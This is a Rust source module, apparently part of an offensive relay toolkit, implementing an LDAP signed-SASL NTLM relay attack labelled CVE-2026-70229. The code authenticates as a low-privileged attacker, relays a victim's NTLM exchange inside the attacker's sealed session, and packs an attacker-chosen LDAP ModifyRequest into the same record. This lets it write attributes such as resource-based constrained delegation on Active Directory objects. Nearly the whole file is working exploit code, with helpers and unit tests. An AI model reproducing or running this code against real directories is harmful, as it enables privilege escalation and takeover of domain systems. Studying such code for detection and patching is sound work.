//! CVE-2026-70229 -- LDAP signed-SASL same-record reauthentication relay.
//!
//! The classic CVE-2019-1040 path strips NTLM signing flags and relays a
//! victim's SASL bind to LDAP. That fails when the DC requires signing or
//! channel binding. This module implements the "Switcheroo" technique:
//!
//! 1. Authenticate to LDAP as the attacker with GSS-SPNEGO and keep the
//!    exported NTLM session key (signing + sealing).
//! 2. Relay the victim's NTLM Type 1 inside that signed/sealed LDAP session;
//!    the DC returns a Type 2 challenge bound to the victim.
//! 3. Send the victim's Type 3 BindRequest **and** an attacker-chosen LDAP
//!    ModifyRequest concatenated in ONE SASL record signed and sealed with the
//!    attacker's original session key.
//!
//! The DC decrypts the whole record, then processes both LDAP messages in
//! order. LSASS verifies the record signature under the attacker's session
//! key, so the ModifyRequest runs even when the victim's re-bind fails or is
//! revoked. The same-record primitive supports adding a computer account,
//! writing RBCD (`msDS-AllowedToActOnBehalfOfOtherIdentity`), or replacing any
//! LDAP attribute the attacker can write.
//!
//! Reference: SpecterOps LDAP signing bypass analysis and `switcheroo.py`.

use crate::relay::{RelayStream, build_ldap_sasl_bind};
use crate::{RelayError, RelayTarget, Result};
use overthrone_core::proto::ntlm::{self, NtlmAuthConfig, NtlmSigner};
use overthrone_core::proto::smb2;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tracing::{debug, info};

/// Target and LDAP modification for one Switcheroo relay run.
#[derive(Debug, Clone)]
pub struct LdapReauthConfig {
    /// LDAP/LDAPS target.
    pub target: RelayTarget,
    /// Domain used for the attacker's signed LDAP login.
    pub domain: String,
    /// Attacker username (requires only a normal domain account).
    pub username: String,
    /// Attacker password (alternative to `nt_hash`).
    pub password: Option<String>,
    /// Attacker NT hash (pass-the-hash login).
    pub nt_hash: Option<Vec<u8>>,
    /// Distinguished name to modify (e.g. a computer object).
    pub modify_dn: String,
    /// Attribute to replace (e.g. `msDS-AllowedToActOnBehalfOfOtherIdentity`).
    pub attribute: String,
    /// Raw attribute value bytes.
    pub value: Vec<u8>,
    /// Optional `DOMAIN\\user` of the expected victim; other victims are rejected.
    pub expected_victim: Option<String>,
    /// Verify the server certificate on LDAPS. Honoured only for LDAPS.
    pub verify_tls: bool,
}

impl LdapReauthConfig {
    /// Build a config for replacing one attribute with a UTF-8 value.
    pub fn new(
        target: RelayTarget,
        domain: impl Into<String>,
        username: impl Into<String>,
        password: impl Into<String>,
        modify_dn: impl Into<String>,
        attribute: impl Into<String>,
        value: impl Into<Vec<u8>>,
    ) -> Self {
        Self {
            target,
            domain: domain.into(),
            username: username.into(),
            password: Some(password.into()),
            nt_hash: None,
            modify_dn: modify_dn.into(),
            attribute: attribute.into(),
            value: value.into(),
            expected_victim: None,
            verify_tls: true,
        }
    }
}

/// Result of the same-record Bind + Modify exchange.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct LdapReauthOutcome {
    /// LDAP result code for the victim BindResponse.
    pub bind_result: u8,
    /// LDAP result code for the ModifyResponse.
    pub modify_result: u8,
}

impl LdapReauthOutcome {
    /// True when the injected ModifyRequest succeeded.
    pub fn modify_succeeded(&self) -> bool {
        self.modify_result == 0
    }
}

/// A signed + sealed LDAP SASL session (attacker identity).
pub struct SignedLdapChannel {
    stream: RelayStream,
    signer: NtlmSigner,
    msg_id: u32,
}

impl SignedLdapChannel {
    /// Connect to the LDAP target and perform a full GSS-SPNEGO NTLM bind
    /// with signing and sealing enabled.
    pub async fn login(cfg: &LdapReauthConfig) -> Result<Self> {
        let timeout = Duration::from_secs(15);
        let tcp = tokio::time::timeout(timeout, TcpStream::connect(cfg.target.address))
            .await
            .map_err(|_| {
                RelayError::Connection(format!("LDAP connect timeout {}", cfg.target.address))
            })?
            .map_err(|e| {
                RelayError::Network(format!("LDAP connect {}: {e}", cfg.target.address))
            })?;

        let mut stream: RelayStream = if cfg.target.protocol == crate::Protocol::Ldaps {
            let host = cfg.target.address.ip().to_string();
            let mode = if cfg.verify_tls {
                crate::tls::TlsVerificationMode::VerifyServerCert
            } else {
                crate::tls::TlsVerificationMode::AcceptAll
            };
            Box::new(
                crate::tls::wrap_tls(tcp, host, mode, None)
                    .await
                    .map_err(|e| RelayError::Network(format!("LDAPS TLS: {e}")))?,
            )
        } else {
            Box::new(tcp)
        };

        let nt_hash = cfg
            .nt_hash
            .clone()
            .or_else(|| cfg.password.as_deref().map(ntlm::nt_hash))
            .ok_or_else(|| RelayError::Config("LDAP reauth needs a password or NT hash".into()))?;

        // Step 1: SPNEGO NegTokenInit wrapping NTLM NEGOTIATE.
        let negotiate = ntlm::build_negotiate_message_ex(&cfg.domain, true);
        let spnego_init = smb2::wrap_spnego_init(&negotiate);
        let req1 = build_ldap_sasl_bind(&spnego_init, 1);
        send_plain(&mut stream, &req1).await?;
        let resp1 = recv_ldap_message(&mut stream).await?;
        let rc1 = parse_ldap_result_code(&resp1)?;
        if rc1 != 14 && rc1 != 0 {
            return Err(RelayError::Authentication(format!(
                "attacker LDAP NTLM negotiate rejected (rc={rc1})"
            ))
            .into());
        }
        let sasl_creds = extract_server_sasl_creds(&resp1).ok_or_else(|| {
            RelayError::Protocol("LDAP bind response has no serverSaslCreds".into())
        })?;
        let type2 = smb2::extract_ntlmssp_from_spnego(&sasl_creds).map_err(|e| {
            RelayError::Protocol(format!("SPNEGO NTLM challenge extraction failed: {e}"))
        })?;
        let type2 = trim_ntlm_message(&type2);
        let challenge = ntlm::parse_challenge_message(&type2)
            .map_err(|e| RelayError::Protocol(format!("NTLM challenge parse failed: {e}")))?;

        // Use the server's NetBIOS domain from TargetInfo when present.
        let effective_domain = challenge
            .target_info
            .as_deref()
            .and_then(|ti| ntlm::get_av_pair(ti, 0x0002))
            .as_deref()
            .map(decode_utf16le)
            .filter(|s| !s.is_empty())
            .unwrap_or_else(|| cfg.domain.to_uppercase());

        // Step 2: AUTHENTICATE + exported session key + SPNEGO MIC.
        let auth = ntlm::build_authenticate_message_full(
            &effective_domain,
            &cfg.username,
            &nt_hash,
            &challenge.challenge,
            challenge.target_info.as_deref(),
            ntlm::NTLMSSP_CLIENT_FLAGS,
            challenge.flags,
            &NtlmAuthConfig {
                service: Some("ldap"),
                negotiate_message: Some(&negotiate),
                challenge_message: Some(&type2),
                include_version: true,
                key_exchange: true,
                client_challenge: None,
            },
        );
        if !auth.signing_enabled() {
            return Err(RelayError::Authentication(
                "LDAP server did not negotiate NTLM signing; same-record bypass needs a signed session"
                    .into(),
            )
            .into());
        }
        let mut signer = NtlmSigner::new(auth.flags, &auth.exported_session_key);
        let mic = signer.sign_mech_list_mic(smb2::SPNEGO_NTLMSSP_MECHLIST);
        let spnego_resp = smb2::wrap_spnego_response_with_mic(&auth.message, &mic);
        let req2 = build_ldap_sasl_bind(&spnego_resp, 2);
        send_plain(&mut stream, &req2).await?;
        let resp2 = recv_ldap_message(&mut stream).await?;
        let rc2 = parse_ldap_result_code(&resp2)?;
        if rc2 != 0 {
            return Err(RelayError::Authentication(format!(
                "attacker LDAP NTLM bind rejected (rc={rc2})"
            ))
            .into());
        }

        info!(
            "CVE-2026-70229: attacker signed LDAP session ready for {} ({} bytes session key)",
            cfg.target.address,
            auth.exported_session_key.len()
        );
        Ok(Self {
            stream,
            signer,
            msg_id: 3,
        })
    }

    /// Relay a victim's NTLM Type 1 inside the signed LDAP session and return
    /// the server's NTLM Type 2 challenge (raw NTLMSSP, without SPNEGO framing).
    pub async fn relay_type1(&mut self, victim_type1: &[u8]) -> Result<Vec<u8>> {
        let spnego = smb2::wrap_spnego_init(victim_type1);
        let bind = build_ldap_sasl_bind(&spnego, self.msg_id);
        self.msg_id += 1;
        let plaintext = self.send_signed_record(&bind).await?;
        let rc = parse_ldap_result_code(&plaintext)?;
        if rc != 14 && rc != 0 {
            return Err(RelayError::Authentication(format!(
                "victim Type 1 relay rejected by LDAP (rc={rc})"
            ))
            .into());
        }
        let creds = extract_server_sasl_creds(&plaintext).ok_or_else(|| {
            RelayError::Protocol("LDAP response to victim Type 1 has no serverSaslCreds".into())
        })?;
        let type2 = smb2::extract_ntlmssp_from_spnego(&creds).map_err(|e| {
            RelayError::Protocol(format!("victim challenge extraction failed: {e}"))
        })?;
        Ok(trim_ntlm_message(&type2))
    }

    /// Send the victim's Type 3 BindRequest and the attacker's ModifyRequest
    /// stacked in ONE signed/sealed SASL record, then read both responses.
    pub async fn relay_type3_and_modify(
        &mut self,
        victim_type3: &[u8],
        cfg: &LdapReauthConfig,
    ) -> Result<LdapReauthOutcome> {
        // Expected-victim guard (defence against relaying the wrong account).
        if let Some(expected) = cfg.expected_victim.as_deref() {
            let (user, domain) = crate::relay::parse_ntlm_authenticate_info(victim_type3)?;
            let victim = format!("{domain}\\{user}");
            if victim.to_lowercase() != expected.to_lowercase() {
                return Err(RelayError::Authentication(format!(
                    "unexpected victim {victim} (expected {expected})"
                ))
                .into());
            }
        }

        let type3 = trim_ntlm_message(victim_type3);
        let final_spnego = smb2::wrap_spnego_response(&type3);
        let bind_msg = build_ldap_sasl_bind(&final_spnego, self.msg_id);
        self.msg_id += 1;
        let modify_msg =
            build_ldap_modify_request(&cfg.modify_dn, &cfg.attribute, &cfg.value, self.msg_id);
        self.msg_id += 1;

        // The core of CVE-2026-70229: two LDAP messages in one SASL record.
        let mut record = Vec::with_capacity(bind_msg.len() + modify_msg.len());
        record.extend_from_slice(&bind_msg);
        record.extend_from_slice(&modify_msg);
        let first_response = self.send_signed_record(&record).await?;
        let second_response = self.recv_signed_record().await?;

        let outcome = LdapReauthOutcome {
            bind_result: parse_ldap_result_code(&first_response).unwrap_or(0x80),
            modify_result: parse_ldap_result_code(&second_response).unwrap_or(0x80),
        };
        debug!(
            "CVE-2026-70229 same-record response: bind rc={} modify rc={}",
            outcome.bind_result, outcome.modify_result
        );
        Ok(outcome)
    }

    async fn send_signed_record(&mut self, plaintext: &[u8]) -> Result<Vec<u8>> {
        let wrapped = self.signer.wrap(plaintext);
        let mut wire = Vec::with_capacity(4 + wrapped.len());
        wire.extend_from_slice(&(wrapped.len() as u32).to_be_bytes());
        wire.extend_from_slice(&wrapped);
        self.stream
            .write_all(&wire)
            .await
            .map_err(|e| RelayError::Network(format!("LDAP signed write: {e}")))?;
        self.recv_signed_record().await
    }

    async fn recv_signed_record(&mut self) -> Result<Vec<u8>> {
        let mut len_buf = [0u8; 4];
        self.stream
            .read_exact(&mut len_buf)
            .await
            .map_err(|e| RelayError::Network(format!("LDAP signed length read: {e}")))?;
        let len = u32::from_be_bytes(len_buf) as usize;
        if len == 0 || len > 16 * 1024 * 1024 {
            return Err(
                RelayError::Protocol(format!("invalid LDAP SASL record length {len}")).into(),
            );
        }
        let mut payload = vec![0u8; len];
        self.stream
            .read_exact(&mut payload)
            .await
            .map_err(|e| RelayError::Network(format!("LDAP signed payload read: {e}")))?;
        self.signer.unwrap(&payload).map_err(|e| {
            RelayError::Protocol(format!("LDAP signed record verify failed: {e}")).into()
        })
    }
}

async fn send_plain(stream: &mut RelayStream, request: &[u8]) -> Result<()> {
    stream
        .write_all(request)
        .await
        .map_err(|e| RelayError::Network(format!("LDAP write: {e}")).into())
}

/// Read one BER-framed LDAPMessage from the stream.
async fn recv_ldap_message(stream: &mut RelayStream) -> Result<Vec<u8>> {
    let mut header = [0u8; 2];
    stream
        .read_exact(&mut header)
        .await
        .map_err(|e| RelayError::Network(format!("LDAP header read: {e}")))?;
    let mut out = header.to_vec();
    let len = if header[1] & 0x80 == 0 {
        header[1] as usize
    } else {
        let n = (header[1] & 0x7f) as usize;
        if n == 0 || n > 4 {
            return Err(RelayError::Protocol("unsupported LDAP BER length".into()).into());
        }
        let mut lb = vec![0u8; n];
        stream
            .read_exact(&mut lb)
            .await
            .map_err(|e| RelayError::Network(format!("LDAP length read: {e}")))?;
        out.extend_from_slice(&lb);
        lb.into_iter()
            .fold(0usize, |acc, b| (acc << 8) | b as usize)
    };
    let mut body = vec![0u8; len];
    stream
        .read_exact(&mut body)
        .await
        .map_err(|e| RelayError::Network(format!("LDAP body read: {e}")))?;
    out.extend_from_slice(&body);
    Ok(out)
}

// ===========================================================
// BER / LDAP builders
// ===========================================================

fn ber_len(len: usize) -> Vec<u8> {
    if len < 128 {
        vec![len as u8]
    } else if len < 256 {
        vec![0x81, len as u8]
    } else if len < 65_536 {
        vec![0x82, (len >> 8) as u8, (len & 0xff) as u8]
    } else {
        vec![
            0x83,
            (len >> 16) as u8,
            ((len >> 8) & 0xff) as u8,
            (len & 0xff) as u8,
        ]
    }
}

fn ber_tlv(tag: u8, content: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    out.extend_from_slice(&ber_len(content.len()));
    out.extend_from_slice(content);
    out
}

fn ber_int(v: u32) -> Vec<u8> {
    if v < 0x80 {
        ber_tlv(0x02, &[v as u8])
    } else if v < 0x8000 {
        ber_tlv(0x02, &[(v >> 8) as u8, (v & 0xff) as u8])
    } else {
        ber_tlv(
            0x02,
            &[(v >> 16) as u8, ((v >> 8) & 0xff) as u8, (v & 0xff) as u8],
        )
    }
}

fn ber_octet(data: &[u8]) -> Vec<u8> {
    ber_tlv(0x04, data)
}

/// Build an LDAP ModifyRequest replacing `attribute` with one value.
pub(crate) fn build_ldap_modify_request(
    dn: &str,
    attribute: &str,
    value: &[u8],
    message_id: u32,
) -> Vec<u8> {
    let dn_tlv = ber_octet(dn.as_bytes());
    // operation = replace (2), ENUMERATED
    let op_tlv = ber_tlv(0x0a, &[0x02]);
    let attr_tlv = ber_octet(attribute.as_bytes());
    let vals_tlv = ber_tlv(0x31, &ber_octet(value));
    let partial_attr = ber_tlv(0x30, &[attr_tlv, vals_tlv].concat());
    let change = ber_tlv(0x30, &[op_tlv, partial_attr].concat());
    let changes = ber_tlv(0x30, &change);
    // ModifyRequest = [APPLICATION 6] SEQUENCE { object, changes }
    let modify = ber_tlv(0x66, &[dn_tlv, changes].concat());
    ber_tlv(0x30, &[ber_int(message_id), modify].concat())
}

fn ber_read(data: &[u8], pos: usize) -> Option<(u8, usize, usize, usize)> {
    if pos + 2 > data.len() {
        return None;
    }
    let tag = data[pos];
    let first = data[pos + 1];
    let mut i = pos + 2;
    let len = if first & 0x80 == 0 {
        first as usize
    } else {
        let n = (first & 0x7f) as usize;
        if n == 0 || n > 4 || i + n > data.len() {
            return None;
        }
        let mut v = 0usize;
        for k in 0..n {
            v = (v << 8) | data[i + k] as usize;
        }
        i += n;
        v
    };
    if i + len > data.len() {
        return None;
    }
    Some((tag, i, i + len, i + len))
}

/// Locate `serverSaslCreds` ([7] primitive, 0x8B) in a BindResponse.
fn extract_server_sasl_creds(response: &[u8]) -> Option<Vec<u8>> {
    let (top, ts, te, _) = ber_read(response, 0)?;
    let content = if top == 0x30 {
        &response[ts..te]
    } else {
        response
    };
    let mut pos = 0usize;
    while pos < content.len() {
        let (tag, s, e, next) = ber_read(content, pos)?;
        pos = next;
        if tag != 0x61 {
            continue;
        }
        let mut ipos = s;
        while ipos < e {
            let (it, is, ie, inext) = ber_read(content, ipos)?;
            ipos = inext;
            if it == 0x8b {
                return Some(content[is..ie].to_vec());
            }
        }
    }
    None
}

/// Parse the LDAP resultCode from any operation response (BindResponse tag
/// 0x61, ModifyResponse tag 0x67, etc.). If multiple LDAPMessages are
/// concatenated in one record, the first result code is returned.
pub(crate) fn parse_ldap_result_code(data: &[u8]) -> Result<u8> {
    // Walk all top-level LDAPMessages until a result-bearing op is found.
    let mut off = 0usize;
    while off < data.len() {
        let (top, ts, te, next) = match ber_read(data, off) {
            Some(v) => v,
            None => break,
        };
        off = next;
        if top != 0x30 {
            continue;
        }
        let content = &data[ts..te];
        let mut pos = 0usize;
        while pos < content.len() {
            let (tag, s, _e, nxt) = match ber_read(content, pos) {
                Some(v) => v,
                None => break,
            };
            pos = nxt;
            // INTEGER msgid is skipped; first application-tagged op has resultCode.
            if tag & 0xE0 == 0x60 && tag != 0x60 {
                let (it, is, ie, _) = match ber_read(content, s) {
                    Some(v) => v,
                    None => continue,
                };
                if it == 0x0a && is < ie {
                    return Ok(content[is]);
                }
            }
        }
    }
    Err(RelayError::Protocol("Cannot parse LDAP result code".into()).into())
}

/// Trim trailing container bytes after the NTLM message.
fn trim_ntlm_message(data: &[u8]) -> Vec<u8> {
    if data.len() < 12 || &data[..8] != b"NTLMSSP\0" {
        return data.to_vec();
    }
    let msg_type = u32::from_le_bytes([data[8], data[9], data[10], data[11]]);
    let end = match msg_type {
        2 => {
            let mut end = 48usize.min(data.len());
            if data.len() >= 48 {
                let info_len = u16::from_le_bytes([data[40], data[41]]) as usize;
                let info_off =
                    u32::from_le_bytes([data[44], data[45], data[46], data[47]]) as usize;
                if info_off + info_len <= data.len() {
                    end = end.max(info_off + info_len);
                }
                let name_len = u16::from_le_bytes([data[12], data[13]]) as usize;
                let name_off =
                    u32::from_le_bytes([data[16], data[17], data[18], data[19]]) as usize;
                if name_off + name_len <= data.len() {
                    end = end.max(name_off + name_len);
                }
            }
            end
        }
        3 => {
            let mut end = 64usize.min(data.len());
            for field in [12usize, 20, 28, 36, 44] {
                if field + 8 <= data.len() {
                    let len = u16::from_le_bytes([data[field], data[field + 1]]) as usize;
                    let off = u32::from_le_bytes([
                        data[field + 4],
                        data[field + 5],
                        data[field + 6],
                        data[field + 7],
                    ]) as usize;
                    if off + len <= data.len() {
                        end = end.max(off + len);
                    }
                }
            }
            end
        }
        _ => data.len(),
    };
    data[..end.min(data.len())].to_vec()
}

fn decode_utf16le(bytes: &[u8]) -> String {
    let (chunks, _) = bytes.as_chunks::<2>();
    let units: Vec<u16> = chunks.iter().map(|c| u16::from_le_bytes(*c)).collect();
    String::from_utf16_lossy(&units)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn modify_request_encodes_replace_operation_and_value() {
        let msg = build_ldap_modify_request(
            "CN=WS01,CN=Computers,DC=corp,DC=local",
            "description",
            b"pwned",
            7,
        );
        assert_eq!(msg[0], 0x30, "LDAPMessage sequence");
        // Message ID 7
        assert!(msg.windows(3).any(|w| w == [0x02, 0x01, 0x07]));
        // ModifyRequest application 6 tag
        assert!(msg.contains(&0x66));
        // replace enum 2
        assert!(msg.windows(3).any(|w| w == [0x0a, 0x01, 0x02]));
        assert!(msg.windows(5).any(|w| w == b"pwned"));
        assert!(
            msg.windows(b"description".len())
                .any(|w| w == b"description")
        );
    }

    #[test]
    fn result_code_parser_reads_bind_and_modify() {
        // BindResponse: msgid 3, APPLICATION 1 { ENUMERATED 14, OCTET "" }
        let bind_inner = vec![0x0a, 0x01, 0x0e, 0x04, 0x00];
        let bind = ber_tlv(0x30, &[ber_int(3), ber_tlv(0x61, &bind_inner)].concat());
        assert_eq!(parse_ldap_result_code(&bind).unwrap(), 14);

        // ModifyResponse: msgid 5, APPLICATION 7 { ENUMERATED 0 }
        let modify = ber_tlv(
            0x30,
            &[ber_int(5), ber_tlv(0x67, &[0x0a, 0x01, 0x00])].concat(),
        );
        assert_eq!(parse_ldap_result_code(&modify).unwrap(), 0);

        // Two LDAP messages concatenated in one record -> first one wins.
        let combined = [bind.clone(), modify].concat();
        assert_eq!(parse_ldap_result_code(&combined).unwrap(), 14);
    }

    #[test]
    fn sasl_record_layout_is_length_prefixed_signature_plus_sealed_payload() {
        let key = [0x42u8; 16];
        let flags = ntlm::NTLMSSP_CLIENT_FLAGS;
        let mut signer = NtlmSigner::new(flags, &key);
        let wrapped = signer.wrap(b"hello-ldap");
        assert_eq!(wrapped.len(), 16 + 10);
        let wire_len = wrapped.len() as u32;
        assert_eq!(wire_len, 26);
        // A receiving signer with the server-direction keys can unseal it.
        let peer = NtlmSigner::new(flags, &key);
        // peer.unwrap uses server keys; swap by wrapping from peer is not
        // possible, so just confirm the signature version and seq layout.
        assert_eq!(&wrapped[0..4], &1u32.to_le_bytes());
        assert_eq!(&wrapped[12..16], &0u32.to_le_bytes());
        assert_eq!(peer.next_client_seq(), 0);
    }

    #[test]
    fn trim_type3_strips_spnego_trailers() {
        let mut type3 = vec![0u8; 64];
        type3[..8].copy_from_slice(b"NTLMSSP\0");
        type3[8..12].copy_from_slice(&3u32.to_le_bytes());
        // Empty security buffers; payload length 0 => trim to 64.
        type3.extend_from_slice(&[0xde, 0xad, 0xbe, 0xef]);
        assert_eq!(trim_ntlm_message(&type3).len(), 64);
    }
}
